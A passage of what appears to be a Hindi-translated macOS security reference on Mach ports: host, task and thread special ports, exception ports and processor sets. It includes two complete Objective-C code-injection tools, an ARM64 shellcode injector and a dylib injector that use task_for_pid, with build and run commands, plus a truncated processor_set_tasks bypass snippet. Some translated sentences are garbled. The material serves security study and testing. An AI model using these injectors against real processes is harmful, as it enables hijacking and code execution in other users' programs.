**संख्या** **8** से शुरू होने वाले पोर्ट **सिस्टम daemon के स्वामित्व में हैं** और इन्हें [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html) में घोषित पाया जा सकता है।

- **होस्ट पोर्ट**: यदि किसी प्रक्रिया के पास इस पोर्ट पर **SEND** अधिकार है, तो वह इसकी routines को कॉल करके **सिस्टम** के बारे में **जानकारी** प्राप्त कर सकती है, जैसे:
  - `host_processor_info`: प्रोसेसर की जानकारी प्राप्त करें
  - `host_info`: होस्ट की जानकारी प्राप्त करें
  - `host_virtual_physical_table_info`: वर्चुअल/फ़िज़िकल पेज टेबल (MACH_VMDEBUG आवश्यक है)
  - `host_statistics`: होस्ट के आँकड़े प्राप्त करें
  - `mach_memory_info`: kernel मेमोरी लेआउट प्राप्त करें
- **Host Priv पोर्ट**: इस पोर्ट पर **SEND** अधिकार वाली प्रक्रिया बूट डेटा दिखाने या kernel extension लोड करने का प्रयास करने जैसी **विशेषाधिकार प्राप्त कार्रवाइयाँ** कर सकती है। यह अनुमति पाने के लिए **प्रक्रिया का root होना आवश्यक है**।
  - इसके अलावा, **`kext_request`** API को कॉल करने के लिए अन्य entitlements **`com.apple.private.kext*`** भी आवश्यक हैं, जो केवल Apple binaries को दिए जाते हैं।
  - कॉल की जा सकने वाली अन्य routines हैं:
    - `host_get_boot_info`: `machine_boot_info()` प्राप्त करें
    - `host_priv_statistics`: विशेषाधिकार प्राप्त आँकड़े प्राप्त करें
    - `vm_allocate_cpm`: निरंतर फ़िज़िकल मेमोरी आवंटित करें
    - `host_processors`: होस्ट प्रोसेसरों को send right दें
    - `mach_vm_wire`: मेमोरी को resident बनाएँ
  - चूँकि **root** यह अनुमति प्राप्त कर सकता है, इसलिए वह **होस्ट के विशेष या exception पोर्ट को हाइजैक करने** के लिए `host_set_[special/exception]_port[s]` को कॉल कर सकता है।

**होस्ट के सभी विशेष पोर्ट देखने** के लिए यह चलाया जा सकता है:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>टास्क के विशेष पोर्ट

ये प्रसिद्ध सेवाओं के लिए आरक्षित पोर्ट हैं। इन्हें `task_[get/set]_special_port` को कॉल करके प्राप्त या सेट किया जा सकता है। इन्हें `task_special_ports.h` में पाया जा सकता है:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

[यहाँ](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html) से:<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[task-self send right]: इस टास्क को नियंत्रित करने के लिए इस्तेमाल होने वाला पोर्ट। इससे टास्क को प्रभावित करने वाले संदेश भेजे जाते हैं। यह **mach_task_self (नीचे Task Ports देखें)** द्वारा लौटाया गया पोर्ट है।
- **TASK_BOOTSTRAP_PORT**\[bootstrap send right]: टास्क का bootstrap पोर्ट। इससे अन्य सिस्टम सेवाओं के पोर्ट प्राप्त करने के अनुरोध भेजे जाते हैं।
- **TASK_HOST_NAME_PORT**\[host-self send right]: संबंधित होस्ट की जानकारी माँगने वाला पोर्ट। यह **mach_host_self** द्वारा लौटाया गया पोर्ट है।
- **TASK_WIRED_LEDGER_PORT**\[ledger send right]: वह पोर्ट जो इस टास्क की wired kernel memory के स्रोत की पहचान करता है।
- **TASK_PAGED_LEDGER_PORT**\[ledger send right]: वह पोर्ट जो इस टास्क की सामान्य प्रबंधित memory के स्रोत की पहचान करता है।

### Task Ports

मूल रूप से Mach में "processes" नहीं थे; उसमें "tasks" थे, जिन्हें threads के container जैसा माना जाता था। जब Mach को BSD के साथ मिलाया गया, तो **प्रत्येक task को एक BSD process से संबद्ध किया गया**। इसलिए प्रत्येक BSD process के पास process होने के लिए आवश्यक विवरण होते हैं और प्रत्येक Mach task की अपनी आंतरिक कार्यप्रणाली भी होती है (अस्तित्वहीन pid 0 को छोड़कर, जो वह `kernel_task`).

इससे संबंधित दो बहुत दिलचस्प फ़ंक्शन हैं:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: उसके द्वारा निर्दिष्ट किए गए से संबंधित task के task por के लिए SEND right प्राप्त करें `pid` और इसे निर्दिष्ट व्यक्ति को दें `target_task_port` (जो आम तौर पर कॉल करने वाला task होता है जिसने इस्तेमाल किया है `mach_task_self()`, लेकिन यह किसी अलग task पर SEND port हो सकता है।)
- `pid_for_task(task, &pid)`: किसी task के लिए SEND right दिए जाने पर, पता लगाएँ कि यह task किस PID से संबंधित है।

task के भीतर कार्रवाइयाँ करने के लिए, task को एक `SEND` स्वयं को कॉल करने का अधिकार `mach_task_self()` (जो इसका उपयोग करता है `task_self_trap` (28)). इस अनुमति के साथ कोई task कई कार्य कर सकता है, जैसे:

- `task_threads`: task के सभी threads के task ports पर SEND अधिकार प्राप्त करें
- `task_info`: किसी task के बारे में जानकारी प्राप्त करें
- `task_suspend/resume`: किसी टास्क को निलंबित करें या फिर से शुरू करें
- `task_[get/set]_special_port`
- `thread_create`: एक थ्रेड बनाएँ
- `task_[get/set]_state`: task की स्थिति नियंत्रित करना
- और अधिक जानकारी [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h) में मिल सकती है

> [!CAUTION]
> ध्यान दें कि किसी **दूसरे task** के task port पर SEND right होने पर, ऐसे कार्य उस दूसरे task पर किए जा सकते हैं।

इसके अलावा, टास्क पोर्ट भी **`vm_map`** पोर्ट, जो कॉल करने वाले को किसी task के भीतर **मेमोरी पढ़ने और उसमें हेरफेर करने** की अनुमति देता है, जैसे फ़ंक्शनों के माध्यम से `vm_read()` और `vm_write()`. इसका मतलब है कि किसी अन्य task के task port पर SEND अधिकार रखने वाला task **उस task में कोड इंजेक्ट कर सकता है**।

याद रखें कि चूँकि **kernel भी एक task है**, अगर कोई **SEND अनुमतियाँ** हासिल कर ले **`kernel_task`**, यह kernel से कुछ भी निष्पादित करवा सकेगा (jailbreaks)।

- कॉल करें `mach_task_self()` कॉलर task के लिए इस port का **नाम प्राप्त करने** हेतु। यह port केवल **विरासत में मिलता है** **के बीच`exec()`**; इसके साथ एक नया टास्क बनाया गया `fork()` एक नया task port प्राप्त करता है (एक विशेष स्थिति में, किसी task को इसके बाद भी एक नया task port मिलता है `exec()`किसी suid binary में)। किसी task को शुरू करके उसका port प्राप्त करने का एकमात्र तरीका ["port swap dance" करना है](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) एक ... करते समय `fork()`.
- पोर्ट तक पहुँचने के लिए ये प्रतिबंध हैं (यहाँ से `macos_task_policy` बाइनरी से `AppleMobileFileIntegrity`):
  - अगर ऐप में **`com.apple.security.get-task-allow` entitlement** वाले प्रोसेस **उसी उपयोगकर्ता के task port तक पहुँच सकते हैं** (डिबगिंग के लिए Xcode आम तौर पर इसे जोड़ता है)। **notarization** प्रक्रिया production releases में इसकी अनुमति नहीं देगी।
  - **`com.apple.system-task-ports`** entitlement वाले ऐप्स kernel को छोड़कर **किसी भी प्रक्रिया का task port** प्राप्त कर सकते हैं। पुराने संस्करणों में इसे **`task_for_pid-allow`** कहा जाता था। यह केवल Apple applications को दिया जाता है।
  - **Root उन applications के task ports तक पहुँच सकता है** जो **hardened** runtime के साथ compile **नहीं** किए गए हैं (और Apple के नहीं हैं)।

**task name port:** _task port_ का एक ऐसा संस्करण जिसके लिए विशेषाधिकार की आवश्यकता नहीं होती। यह task को संदर्भित करता है, लेकिन उसे नियंत्रित करने की अनुमति नहीं देता। इसके माध्यम से जो एकमात्र चीज़ उपलब्ध लगती है, वह है `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>थ्रेड पोर्ट

थ्रेडों से भी पोर्ट जुड़े होते हैं, जो टास्क द्वारा **`task_threads`** को कॉल करने पर और प्रोसेसर से `processor_set_threads` द्वारा दिखाई देते हैं। थ्रेड पोर्ट पर SEND अधिकार, उस फ़ंक्शन का उपयोग करने की अनुमति देता है जो उस `thread_act` subsystem, जैसे:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

कोई भी thread **`mach_thread_sef`** को कॉल करके इस port को प्राप्त कर सकता है।

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Task port के ज़रिए thread में Shellcode Injection

आप यहाँ से shellcode प्राप्त कर सकते हैं:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

पिछले प्रोग्राम को **कंपाइल** करें और उसी उपयोगकर्ता के अधिकारों से कोड इंजेक्ट कर सकने के लिए **entitlements** जोड़ें (अन्यथा आपको **sudo** का उपयोग करना होगा)।<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> iOS पर यह काम करे, इसके लिए आपको `dynamic-codesigning` entitlement चाहिए, ताकि आप writable memory को executable बना सकें।

### <span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Task port के माध्यम से thread में Dylib Injection

macOS में **threads** को **Mach** के माध्यम से या **posix `pthread` api** का उपयोग करके नियंत्रित किया जा सकता है। पिछले injection में हमने जो thread बनाया था, वह Mach api का उपयोग करके बनाया गया था, इसलिए **वह posix compliant नहीं है**।

किसी command को चलाने के लिए **साधारण shellcode inject करना** संभव था, क्योंकि उसे **posix के साथ काम करने की आवश्यकता नहीं थी**; उसे केवल Mach के साथ काम करना था। **अधिक जटिल injections** के लिए **thread** का **posix compliant** होना भी आवश्यक होगा।

इसलिए, **thread को बेहतर बनाने** के लिए उसे **`pthread_create_from_mach_thread` को call करना** चाहिए, जो **एक वैध pthread बनाएगा**। फिर यह नया pthread **dlopen को call कर सकता है**, ताकि सिस्टम से **एक dylib load कर सके**। इस तरह, अलग-अलग कार्यों के लिए नया shellcode लिखने के बजाय custom libraries load की जा सकती हैं।<sup>[[2]](#references)</sup>

आपको **उदाहरण dylibs** यहाँ मिल सकती हैं (उदाहरण के लिए, वह dylib जो एक log बनाती है और फिर आप उसे सुन सकते हैं):


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Task port के माध्यम से Thread Hijacking <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

इस तकनीक में किसी process के एक thread को hijack किया जाता है:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>Task Port Injection का पता लगाना

`task_for_pid` या `thread_create_*` को call करने पर kernel के struct task में एक counter बढ़ता है, जिसे user mode से task_info(task, TASK_EXTMOD_INFO, ...) call करके देखा जा सकता है।

## Exception Ports

जब किसी thread में exception होता है, तो वह उस thread के निर्धारित exception port पर भेजा जाता है। यदि thread उसे handle नहीं करता, तो वह task exception ports पर भेजा जाता है। यदि task भी उसे handle नहीं करता, तो वह host port पर भेजा जाता है, जिसे launchd प्रबंधित करता है (जहाँ उसे स्वीकार किया जाता है)। इसे exception triage कहते हैं।

ध्यान दें कि अंत में, यदि report को ठीक से handle नहीं किया जाता, तो आमतौर पर उसे ReportCrash daemon handle करता है। हालाँकि, उसी task का कोई दूसरा thread भी exception को संभाल सकता है; `PLCreashReporter` जैसे crash reporting tools यही करते हैं।

## <span class="translation-source-anchor" id="other-objects"></span>अन्य Objects

### Clock

कोई भी user clock के बारे में जानकारी प्राप्त कर सकता है, लेकिन समय सेट करने या अन्य settings बदलने के लिए root होना आवश्यक है।

जानकारी पाने के लिए `clock` subsystem के functions call किए जा सकते हैं, जैसे: `clock_get_time`, `clock_get_attributtes` या `clock_alarm`\
मान बदलने के लिए `clock_priv` subsystem का उपयोग `clock_set_time` और `clock_set_attributes` जैसे functions के साथ किया जा सकता है।

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>Processors और Processor Set

processor APIs, `processor_start`, `processor_exit`, `processor_info`, और `processor_get_assignment` जैसे functions के माध्यम से एक logical processor को नियंत्रित करने की सुविधा देते हैं।

इसके अलावा, **processor set** APIs कई processors को एक समूह में रखने का तरीका प्रदान करते हैं। **`processor_set_default`** को call करके default processor set प्राप्त किया जा सकता है।\
processor set के साथ काम करने के लिए कुछ उपयोगी APIs ये हैं:

- `processor_set_statistics`
- `processor_set_tasks`: processor set के सभी tasks के send rights का एक array लौटाता है
- `processor_set_threads`: processor set के सभी threads के send rights का एक array लौटाता है
- `processor_set_stack_usage`
- `processor_set_info`

जैसा कि [**इस पोस्ट**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/) में बताया गया है, पहले **`processor_set_tasks`** को call करके और हर process पर एक host port प्राप्त करके, दूसरे processes के task ports हासिल करने की पहले बताई गई सुरक्षा को bypass करना और उन processes को नियंत्रित करना संभव था।<sup>[[10]](#references)</sup>\
आजकल उस function का उपयोग करने के लिए root होना आवश्यक है और यह सुरक्षित है, इसलिए ये ports केवल असुरक्षित processes पर ही प्राप्त किए जा सकते हैं।<sup>[[10]](#references)</sup>

आप इसे इस तरह आज़मा सकते हैं:

<details>

<summary><strong>processor_set_tasks का code</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
